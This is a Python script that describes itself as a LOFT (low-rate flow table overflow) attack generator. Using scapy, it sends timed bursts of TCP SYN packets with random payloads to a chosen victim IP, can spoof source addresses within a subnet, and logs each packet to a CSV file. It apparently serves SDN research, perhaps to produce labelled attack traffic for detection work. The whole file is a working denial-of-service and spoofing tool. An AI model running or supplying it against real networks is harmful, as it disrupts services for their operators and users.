#!/usr/bin/env python3
import argparse
import random
import time
import csv
import os
from datetime import datetime

from scapy.all import IP, TCP, Raw, send, RandShort
import os as _os

_PAYLOAD_POOL = [
    b"GET /index.html HTTP/1.1\r\nHost: victim\r\n\r\n",
    bytes(_os.urandom(64)),
    b"A" * 40,
    b"",
]


def random_src_ip(spoof_subnet=None):
    if not spoof_subnet:
        return None
    base, mask = spoof_subnet.split("/")
    parts = [int(x) for x in base.split(".")]
    parts[-1] = random.randint(2, 254)
    return ".".join(str(p) for p in parts)


def run_attack(victim_ip, af, anp, duration, spoof_subnet, log_path):
    end_time = time.time() + duration
    burst_id = 0

    os.makedirs(os.path.dirname(log_path) or ".", exist_ok=True)
    new_log = not os.path.exists(log_path)
    with open(log_path, "a", newline="") as f:
        writer = csv.writer(f)
        if new_log:
            writer.writerow(["timestamp", "burst_id", "victim_ip", "src_ip", "src_port", "dst_port"])

        print(f"[loft_attack] Starting attack: victim={victim_ip} AF={af}s ANP={anp} duration={duration}s")
        while time.time() < end_time:
            burst_id += 1
            ts = datetime.utcnow().isoformat()
            for _ in range(anp):
                src_ip = random_src_ip(spoof_subnet)
                sport = random.randint(1024, 65535)
                dport = random.choice([80, 443, 22, 8080, 5000])
                payload = random.choice(_PAYLOAD_POOL)
                pkt = IP(dst=victim_ip, src=src_ip) / TCP(sport=sport, dport=dport, flags="S") / Raw(load=payload)
                send(pkt, verbose=False)
                writer.writerow([ts, burst_id, victim_ip, src_ip or "unspoofed", sport, dport])
            f.flush()
            print(f"[loft_attack] burst {burst_id}: sent {anp} new-flow packets to {victim_ip}")
            time.sleep(af)

    print(f"[loft_attack] Done. Attack packet log written to {log_path}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="LOFT (low-rate flow table overflow) attack generator")
    ap.add_argument("--victim", required=True, help="Victim host IP, e.g. 10.0.0.5")
    ap.add_argument("--af", type=float, default=8, help="Attack Frequency: seconds between bursts (4-19)")
    ap.add_argument("--anp", type=int, default=40, help="Added New Packets per burst (20-80)")
    ap.add_argument("--duration", type=int, default=300, help="Total attack duration in seconds")
    ap.add_argument("--spoof-subnet", default=None,
                     help="If set (e.g. 10.0.0.0/24), randomizes source IP within this subnet per packet")
    ap.add_argument("--log", default="/tmp/flora_attack_packets.csv", help="Where to log sent attack packets")
    args = ap.parse_args()

    run_attack(args.victim, args.af, args.anp, args.duration, args.spoof_subnet, args.log)
